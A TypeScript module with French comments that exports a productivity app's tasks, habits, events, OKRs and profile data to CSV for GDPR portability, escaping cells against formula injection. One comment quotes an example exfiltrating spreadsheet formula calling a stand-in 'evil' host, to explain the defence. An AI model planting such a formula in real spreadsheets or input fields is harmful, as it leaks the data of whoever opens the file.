/**
 * CSV export — utilitaires client-side pour exporter tâches, habitudes,
 * événements et OKR au format CSV (RFC 4180-ish).
 *
 * Pas de dépendance — String concat + Blob download. Compatible Excel + Google
 * Sheets (le séparateur est la virgule, l'encoding est UTF-8 avec BOM pour
 * forcer Excel à reconnaître les caractères accentués).
 */

import { effectiveStatus, type Task, type TaskDependency } from '@/modules/tasks';
import type { Habit } from '@/modules/habits';
import type { Profile } from '@/modules/profile';
import type { CalendarEvent } from '@/modules/events';
import type { OKR } from '@/modules/okrs';
import type { KRCompletion } from '@/modules/kr-completions';
import type { MyOrgRoleAssignment } from '@/modules/organizations/roles.types';
import type { OrgAbsence } from '@/modules/org-absences/types';
import type { TeamLink } from '@/modules/team-attachments/types';
import type { Category } from '@/modules/categories';
import type { TaskList } from '@/modules/lists';
import { translator } from '@/i18n/useT';

// ⚠️ Namespace `csv` et non `common` : `common` est eager (chunk d'entrée) et
// ces libellés ne servent qu'aux deux écrans qui exportent. Les routes qui
// montent un export DOIVENT déclarer 'csv' dans `App.tsx`, sinon les en-têtes
// sortiraient en clés brutes — c'est ce que verrouille
// `lazy-namespaces.guard.test.ts`.

/**
 * Échappe une valeur pour CSV : entoure de guillemets si contient virgule,
 * guillemet, ou retour à la ligne. Les guillemets internes sont doublés.
 *
 * Protège aussi contre la **CSV formula injection** (faille N11) : Excel /
 * Google Sheets interprètent comme formule toute cellule dont le 1er caractère
 * est `= + - @ \t \r`. Un nom de tâche `=HYPERLINK("http://evil/?leak="&A1)`
 * exfiltrerait des données à l'ouverture du fichier. Le mitigateur standard
 * (OWASP) est de préfixer une apostrophe (`'`) — invisible à l'affichage,
 * neutralise l'interprétation formule.
 */
export function escapeCSV(value: unknown): string {
  if (value === null || value === undefined) return '';
  let str = String(value);
  if (str.length > 0 && /^[=+\-@\t\r]/.test(str)) {
    str = `'${str}`;
  }
  if (/[",\n\r]/.test(str)) {
    return `"${str.replace(/"/g, '""')}"`;
  }
  return str;
}

export function rowsToCSV(headers: string[], rows: unknown[][]): string {
  const head = headers.map(escapeCSV).join(',');
  const body = rows.map(r => r.map(escapeCSV).join(',')).join('\n');
  // BOM UTF-8 pour Excel (sinon les accents s'affichent en gibberish)
  //  = zero-width no-break space = UTF-8 BOM
  return `\uFEFF${head}\n${body}`;
}

function download(filename: string, content: string) {
  const blob = new Blob([content], { type: 'text/csv;charset=utf-8' });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url;
  a.download = filename;
  document.body.appendChild(a);
  a.click();
  document.body.removeChild(a);
  URL.revokeObjectURL(url);
}

function todayStr(): string {
  return new Date().toISOString().split('T')[0];
}

/**
 * Export CSV générique (headers + rows déjà construits) — même échappement
 * anti formula-injection (N11) que les exports par module. Le nom de fichier
 * est suffixé de la date du jour.
 */
export function downloadCSV(baseName: string, headers: string[], rows: unknown[][]): void {
  download(`${baseName}-${todayStr()}.csv`, rowsToCSV(headers, rows));
}


// ═══════════════════════════════════════════════════════════════════
// Libellés — catalogue `common.csv`, jamais des littéraux
// ═══════════════════════════════════════════════════════════════════
//
// L'export CSV est le support du droit à la PORTABILITÉ (RGPD art. 20) : les
// en-têtes, noms de fichiers et « Oui / Non » viennent du catalogue, jamais en
// dur en français.
//
// `translator` est appelé DANS chaque fonction, jamais au niveau du module :
// évalué à l'import, il figerait la langue pour toute la session.

/** Un en-tête de colonne. */
const col = (key: string): string => {
  const t = translator('csv').t;
  return t(`col.${key}` as Parameters<typeof t>[0]);
};

/** Les en-têtes d'un tableau, dans l'ordre. */
const cols = (...keys: string[]): string[] => keys.map(col);

/** « Oui » / « Non » (majuscule) — la forme des colonnes booléennes. */
const bool = (value: boolean): string => {
  const t = translator('csv').t;
  return t(value ? 'yes' : 'no');
};

/** « oui » / « non » (minuscule) — la forme des lignes clé/valeur du profil. */
const boolLower = (value: boolean): string => {
  const t = translator('csv').t;
  return t(value ? 'yesLower' : 'noLower');
};

/** Nom de fichier localisé, suffixé de la date du jour. */
const fileName = (key: string): string => {
  const t = translator('csv').t;
  return `${t(`file.${key}` as Parameters<typeof t>[0])}-${todayStr()}.csv`;
};
// ═══════════════════════════════════════════════════════════════════
// Exports par module
// ═══════════════════════════════════════════════════════════════════

/**
 * Tâches.
 *
 * Toute nouvelle donnée SAISIE doit rejoindre cette fonction (`description`,
 * `sous-tâches`, `récurrence`, `KR lié`, `complétée le`, seule trace de QUAND le
 * travail a été fait) : sans cela la portabilité (art. 20) est incomplète.
 *
 * Les sous-tâches sont aplaties en une cellule lisible plutôt qu'en JSON : un
 * export de portabilité doit s'ouvrir dans un tableur, pas se parser.
 */
export function exportTasksCSV(tasks: Task[]): void {
  const headers = cols(
    'id', 'name', 'description', 'category', 'priority', 'deadline',
    'durationMin', 'recurrence', 'subtasks', 'linkedKr',
    'completed', 'completedAt', 'status', 'health', 'bookmarked', 'createdAt', 'visibility', 'archivedAt',
  );
  const rows = tasks.map(t => [
    t.id,
    t.name,
    t.description || '',
    t.category,
    t.priority,
    t.deadline,
    t.estimatedTime,
    t.recurrence ?? 'none',
    (t.subtasks ?? []).map(st => `${st.completed ? '[x]' : '[ ]'} ${st.name}`).join(' | '),
    t.krId || '',
    bool(t.completed),
    t.completedAt || '',
    // Statut et état (mig. 214) : choisis par la personne sur le Tableau ou la
    // fiche, donc dus au titre de l'article 20. Valeurs brutes, comme
    // `recurrence` : un export de portabilité doit se relire par une machine.
    effectiveStatus(t),
    t.health ?? '',
    bool(t.bookmarked),
    t.createdAt,
    // Visibilité sur le profil (mig. 270), choisie par la personne ; vide = comme la catégorie.
    t.visibility ?? '',
    t.archivedAt ?? '', // mig. 311
  ]);
  download(fileName('tasks'), rowsToCSV(headers, rows));
}

/**
 * Dépendances entre tâches personnelles (mig. 132) — « bloquée par ».
 *
 * Le graphe est SAISI par la personne : c'est l'ordre dans lequel elle a
 * décidé de faire son travail, donc une donnée « fournie » au sens de
 * l'article 20.
 *
 * Une ligne par arête, dans le sens de la table : la tâche BLOQUÉE puis la
 * tâche BLOQUANTE. Les noms accompagnent les identifiants pour que le fichier
 * se lise dans un tableur sans recouper le fichier des tâches ; un nom
 * introuvable reste vide, l'arête n'est jamais omise.
 */
export function exportTaskDependenciesCSV(dependencies: TaskDependency[], tasks: Task[]): void {
  const names = new Map(tasks.map((t) => [t.id, t.name]));
  const headers = cols('blockedTask', 'blockedTaskName', 'blockingTask', 'blockingTaskName');
  const rows = dependencies.map((d) => [
    d.taskId,
    names.get(d.taskId) ?? '',
    d.dependsOnId,
    names.get(d.dependsOnId) ?? '',
  ]);
  download(fileName('taskDependencies'), rowsToCSV(headers, rows));
}

export function exportHabitsCSV(habits: Habit[]): void {
  // `icon` est un choix de la personne (`Habit.icon`, écrit par `mapToDb`), donc
  // portable au sens de l'article 20 : `npm run check:portability` le vérifie.
  const headers = cols('id', 'name', 'description', 'frequency', 'durationMin', 'color', 'icon', 'completions', 'completedDays', 'createdAt', 'scheduledDays', 'scheduleHistory', 'visibility');
  const rows = habits.map(h => {
    // ⚠️ `completionsTotal` d'abord : depuis la mig. 119, `h.completions` est
    // borné à une fenêtre glissante en mode Supabase. Compter dessus donnerait
    // un export TRONQUÉ — inacceptable pour un export, qui est le support du
    // droit à la portabilité (RGPD art. 20). Le repli couvre la démo et le
    // repository local, où `completions` contient tout.
    //
    // ⚠️ Le repli applique les MÊMES exclusions que le SQL (clé au format
    // `YYYY-MM-DD`, jour non futur) : sans ça, le même jeu de données donnait
    // deux totaux différents entre la démo et la production, dans un export
    // censé faire foi.
    const today = new Date().toLocaleDateString('en-CA');
    const days = Object.entries(h.completions)
      .filter(([day, done]) => done && /^\d{4}-\d{2}-\d{2}$/.test(day) && day <= today)
      .map(([day]) => day)
      .sort();
    const completionsCount = h.completionsTotal ?? days.length;
    return [
      h.id,
      h.name,
      h.description || '',
      h.frequency,
      h.estimatedTime,
      h.color,
      h.icon,
      completionsCount,
      // Les jours cochés eux-mêmes, pas seulement leur nombre : l'appelant passe
      // l'historique complet (`fetchAllForExport`), jamais la fenêtre d'affichage.
      days.join(' '),
      h.createdAt || '',
      // Jours prévus (mig. 254), choisis par la personne : 0 = dimanche, vide = tous les jours.
      (h.scheduledDays ?? []).join(' '),
      h.scheduleHistory?.length ? JSON.stringify(h.scheduleHistory) : '',
      h.visibility ?? '',
    ];
  });
  download(fileName('habits'), rowsToCSV(headers, rows));
}

/**
 * Événements.
 *
 * ⚠️ « Récurrent : Oui » ne suffisait pas à reconstituer l'agenda (R-09) : la
 * règle de répétition, les jours cochés et les occurrences supprimées sont
 * autant de choix de la personne. On exporte la règle elle-même, ses jours et
 * ses exceptions, plus la tâche liée quand le créneau en planifie une.
 */
export function exportEventsCSV(events: CalendarEvent[]): void {
  const headers = cols(
    'id', 'title', 'start', 'end', 'color', 'description', 'notes',
    'recurrence', 'recurrenceDays', 'removedOccurrences',
    'linkedTask', 'private',
  );
  const rows = events.map(e => [
    e.id,
    e.title,
    e.start,
    e.end,
    e.color || '',
    e.description || '',
    e.notes || '',
    e.recurrence ?? 'none',
    (e.recurrenceDays ?? []).join(' '),
    (e.exceptions ?? []).join(' '),
    e.taskId || '',
    bool(!!e.isPrivate),
  ]);
  download(fileName('events'), rowsToCSV(headers, rows));
}

export function exportOKRsCSV(okrs: OKR[]): void {
  // Une ligne par KR (avec OKR parent dénormalisé), plus exploitable en tableur
  const headers = cols(
    'okrId',
    'okrTitle',
    'okrDescription',
    'okrCategory',
    'okrProgress',
    'okrStart',
    'okrEnd',
    'okrVisibility',
    'krTitle',
    'krCurrent',
    'krTarget',
    'krUnit',
    'krCompleted',
    // `estimatedTime` porte le temps investi sur les OKR (`workTimeCalculator`) et
    // `weight` la pondération choisie : sans eux la progression réelle n'est pas
    // recalculable depuis l'export.
    'krDurationMin',
    'krWeight',
  );
  const rows: unknown[][] = [];
  okrs.forEach(okr => {
    if (okr.keyResults.length === 0) {
      rows.push([okr.id, okr.title, okr.description, okr.category, okr.progress, okr.startDate, okr.endDate, okr.visibility ?? '', '', '', '', '', '', '', '']);
    } else {
      okr.keyResults.forEach(kr => {
        rows.push([
          okr.id,
          okr.title,
          okr.description,
          okr.category,
          okr.progress,
          okr.startDate,
          okr.endDate,
          okr.visibility ?? '',
          kr.title,
          kr.currentValue,
          kr.targetValue,
          kr.unit,
          bool(kr.completed),
          kr.estimatedTime,
          kr.weight ?? '',
        ]);
      });
    }
  });
  download(fileName('okrs'), rowsToCSV(headers, rows));
}

/**
 * Journal des complétions de résultats clés (`kr_completions`).
 *
 * C'est la seule trace de QUAND chaque résultat clé a été atteint : le fichier
 * des OKR ne dit que l'état présent. Même raisonnement que `completedAt` des
 * tâches.
 *
 * Les titres sont les instantanés pris à la complétion (un OKR renommé depuis
 * garde ici le nom qu'il portait ce jour-là), c'est ce qui rend le fichier
 * lisible même après la suppression de l'objectif.
 */
export function exportKRCompletionsCSV(completions: KRCompletion[]): void {
  const headers = cols('completedAt', 'okrId', 'okrTitle', 'krId', 'krTitle');
  const rows = completions.map((c) => [c.completedAt, c.okrId, c.okrTitle, c.krId, c.krTitle]);
  download(fileName('krCompletions'), rowsToCSV(headers, rows));
}

/**
 * Rôles personnalisés reçus dans une organisation (`org_member_roles`, mig. 219).
 *
 * Le rôle est attribué PAR l'organisation, mais il concerne la personne : quels
 * droits elle a détenus, et de quand à quand. L'article 15 y donnerait accès ;
 * l'export est l'endroit où elle le lit.
 *
 * ❌ `grantedBy` ne sort JAMAIS : il désigne une AUTRE personne. Seules les
 *    attributions de la personne connectée arrivent ici (filtre dans
 *    `getMyAssignments`, la RLS laissant lire toute l'organisation).
 */
export function exportOrgRolesCSV(assignments: MyOrgRoleAssignment[]): void {
  const headers = cols('organization', 'role', 'roleName', 'permissions', 'startsAt', 'endsAt');
  const rows = assignments.map((a) => [
    a.orgId,
    a.roleId,
    a.roleName,
    a.grantedKeys.join(' '),
    a.startsAt,
    a.endsAt ?? '',
  ]);
  download(fileName('orgRoles'), rowsToCSV(headers, rows));
}

/**
 * Absences déclarées en entreprise (`org_absences`, mig. 275) : l'organisation
 * et deux dates. Seules celles de la personne arrivent ici (`getMyAbsences`).
 */
export function exportOrgAbsencesCSV(absences: OrgAbsence[]): void {
  const headers = cols('organization', 'start', 'end');
  download(fileName('orgAbsences'), rowsToCSV(headers, absences.map((a) => [a.orgId, a.startDay, a.endDay])));
}

/**
 * Liens ajoutés en entreprise (`team_attachments`, mig. 285). Seuls ceux de la
 * personne arrivent ici (`getMyLinks`) : la RLS montre aussi ceux des autres.
 */
export function exportTeamLinksCSV(links: TeamLink[]): void {
  const headers = cols('organization', 'project', 'task', 'title', 'url', 'addedAt');
  download(fileName('teamLinks'), rowsToCSV(headers, links.map((l) => [l.orgId, l.projectId ?? '', l.taskId ?? '', l.title ?? '', l.url, l.createdAt])));
}

/**
 * Profil — identité et préférences fournies par la personne.
 *
 * Donnée la plus évidemment « fournie par la personne » au sens de l'article 20 :
 * son nom et son adresse.
 *
 * ❌ Ne jamais exporter l'URL de l'avatar : c'est une URL de stockage signée
 *    ou publique, pas une donnée que la personne a fournie. On indique sa
 *    PRÉSENCE, ce qui suffit à savoir qu'il faut la réclamer.
 */
export interface ExportedProfile {
  id: string;
  name: string;
  email: string;
  avatar?: string;
  autoValidation?: boolean;
  /** Pseudo et visibilités (`profiles`, mig. 270). `null` : profil social indisponible. */
  social?: Pick<Profile, 'username' | 'publicProfile' | 'preferences'> | null;
}

export function exportProfileCSV(profile: ExportedProfile): void {
  const headers = cols('field', 'value');
  const rows: unknown[][] = [
    [col('identifier'), profile.id],
    [col('name'), profile.name],
    [col('email'), profile.email],
    [col('avatar'), boolLower(!!profile.avatar)],
    [col('autoValidation'), boolLower(!!profile.autoValidation)],
  ];
  const { social } = profile;
  if (social) {
    const p = social.preferences;
    const labels = cols(
      'username', 'publicProfile', 'defaultVisibilityHabits', 'defaultVisibilityOkrs',
      'statsTasksVisibility', 'statsHabitsVisibility', 'statsKrVisibility', 'statsAgendaVisibility', 'worktimeVisibility',
    );
    const values = [
      social.username ?? '', boolLower(social.publicProfile), p?.defaultVisibilityHabits, p?.defaultVisibilityOkrs,
      p?.statsTasksVisibility, p?.statsHabitsVisibility, p?.statsKrVisibility, p?.statsAgendaVisibility, p?.worktimeVisibility,
    ];
    labels.forEach((label, i) => rows.push([label, values[i] ?? '']));
  }
  download(fileName('profile'), rowsToCSV(headers, rows));
}

/** Catégories — créées par la personne, donc portables. */
export function exportCategoriesCSV(categories: Category[]): void {
  // `parent` : l'ARBRE des catégories est construit par la personne (mig. 143,
  // `parentId`) ; l'exporter sans lui rend une liste plate, donc une organisation
  // perdue.
  const headers = cols('id', 'name', 'color', 'parent', 'visibility');
  const rows = categories.map((c) => [c.id, c.name, c.color, c.parentId ?? '', c.visibility ?? '']);
  download(fileName('categories'), rowsToCSV(headers, rows));
}

/**
 * Listes — y compris les listes intelligentes.
 *
 * `taskIds` est exporté en COMPTE et non en liste d'identifiants : le
 * rattachement d'une tâche à une liste est déjà porté par l'export des tâches,
 * et recopier des centaines d'identifiants dans une cellule rendrait le
 * fichier illisible sans rien ajouter.
 */
export function exportListsCSV(lists: TaskList[]): void {
  const headers = cols('id', 'name', 'color', 'type', 'smartRule', 'taskCount');
  const rows = lists.map((l) => [
    l.id,
    l.name,
    l.color,
    l.type ?? 'manual',
    l.smartRule ?? '',
    l.taskIds?.length ?? 0,
  ]);
  download(fileName('lists'), rowsToCSV(headers, rows));
}

/**
 * Export combiné — déclenche les téléchargements en séquence (Safari refuse
 * souvent plusieurs `.click()` simultanés, on les espace de 150 ms).
 *
 * ⚠️ Toute nouvelle donnée SAISIE par l'utilisateur doit rejoindre cette
 * fonction, sinon l'export cesse silencieusement d'être complet.
 */
/**
 * ✅ Tâches, événements, jours cochés des habitudes et journal des KR : relus
 * SANS plafond (pages de clé enchaînées, `fetchAllByCursor`), au clic sauf le journal.
 * ⚠️ PLAFOND restant : habitudes et OKR passent encore par `fetchAllPages`,
 * borné à `MAX_ROWS = 5000` ; au-delà, un toast et Sentry le signalent (cf.
 * `pagination.warning.ts`). Une ligne par habitude ou par objectif : la borne
 * est hors d'atteinte d'un compte réel.
 */
export function exportAllCSV(data: {
  tasks: Task[];
  taskDependencies: TaskDependency[];
  habits: Habit[];
  events: CalendarEvent[];
  okrs: OKR[];
  categories: Category[];
  lists: TaskList[];
  krCompletions: KRCompletion[];
  orgRoles: MyOrgRoleAssignment[];
  orgAbsences: OrgAbsence[];
  teamLinks: TeamLink[];
  profile: ExportedProfile;
}): void {
  exportTasksCSV(data.tasks);
  setTimeout(() => exportHabitsCSV(data.habits), 150);
  setTimeout(() => exportEventsCSV(data.events), 300);
  setTimeout(() => exportOKRsCSV(data.okrs), 450);
  setTimeout(() => exportCategoriesCSV(data.categories), 600);
  setTimeout(() => exportListsCSV(data.lists), 750);
  setTimeout(() => exportProfileCSV(data.profile), 900);
  setTimeout(() => exportTaskDependenciesCSV(data.taskDependencies, data.tasks), 1050);
  setTimeout(() => exportKRCompletionsCSV(data.krCompletions), 1200);
  setTimeout(() => exportOrgRolesCSV(data.orgRoles), 1350);
  setTimeout(() => exportOrgAbsencesCSV(data.orgAbsences), 1500);
  setTimeout(() => exportTeamLinksCSV(data.teamLinks), 1650);
}
